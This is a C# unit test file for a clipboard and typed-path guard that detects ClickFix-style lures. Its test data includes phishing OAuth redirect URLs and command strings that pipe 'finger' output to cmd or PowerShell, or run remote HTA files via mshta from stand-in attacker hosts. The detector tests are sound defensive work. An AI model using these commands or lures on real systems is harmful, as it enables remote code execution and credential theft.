// SPDX-License-Identifier: GPL-3.0-or-later
using LockTier.Presentation;
using Xunit;

namespace LockTier.Presentation.Tests;

public sealed class ConsentFixAndFileFix20Tests
{
    [Theory]
    [InlineData("https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=abc&state=123&redirect_uri=https%3A%2F%2Fevil-phish.example%2Fsteal")]
    [InlineData("https://evil-consent.example/callback?code=0.AXEA_real_auth_code_12345&state=xyz")]
    public void ConsentFix_warns_without_auto_clear_on_external_oauth_lures(string url)
    {
        var res = ClipboardClickFixGuard.Inspect(url);
        Assert.Equal(ClipboardVerdict.Warn, res.Verdict);
        Assert.Equal("security:consentfix", res.Category);
        Assert.False(res.ShouldAutoClear);
    }

    [Theory]
    [InlineData("http://127.0.0.1:54321/callback?code=abc123&state=xyz")]
    [InlineData("http://localhost:3000/oauth/callback?code=abc123&state=xyz")]
    [InlineData("https://claude.ai/oauth/authorize?client_id=123&state=abc&redirect_uri=https%3A%2F%2Fclaude.ai%2Fcallback")]
    [InlineData("https://github.com/login/oauth/authorize?client_id=123&state=abc&redirect_uri=http%3A%2F%2Flocalhost%3A8080%2Fcb")]
    public void ConsentFix_never_warns_on_loopback_or_trusted_sign_in_urls(string url)
    {
        var res = ClipboardClickFixGuard.Inspect(url);
        Assert.Equal(ClipboardVerdict.Clean, res.Verdict);
    }

    [Theory]
    [InlineData("finger user@evil.example | cmd")]
    [InlineData("finger.exe payload@198.51.100.2 | powershell")]
    [InlineData("C:\\Users\\Public\\Documents\\Invoice.pdf                    \\\\evil\\share\\run.hta")]
    [InlineData("Cache_Data\\f_000123 mshta.exe payload.hta")]
    public void FileFix20_and_CrashFix_block_finger_pipes_and_hta_smuggling(string payload)
    {
        var res = ClipboardClickFixGuard.Inspect(payload);
        Assert.Equal(ClipboardVerdict.Block, res.Verdict);
        Assert.True(res.ShouldAutoClear);
    }

    [Fact]
    public void Explorer_TypedPaths_audit_helper_flags_commands_and_allows_normal_folders()
    {
        Assert.True(OsHardeningAuditor.IsSuspiciousTypedPathEntry("mshta https://evil.example/a.hta"));
        Assert.True(OsHardeningAuditor.IsSuspiciousTypedPathEntry("finger a@evil.example | cmd"));
        Assert.False(OsHardeningAuditor.IsSuspiciousTypedPathEntry(@"C:\Users\alice\Documents\Projects"));
        Assert.False(OsHardeningAuditor.IsSuspiciousTypedPathEntry(@"D:\Websites\Software\Ironshroud"));
    }
}
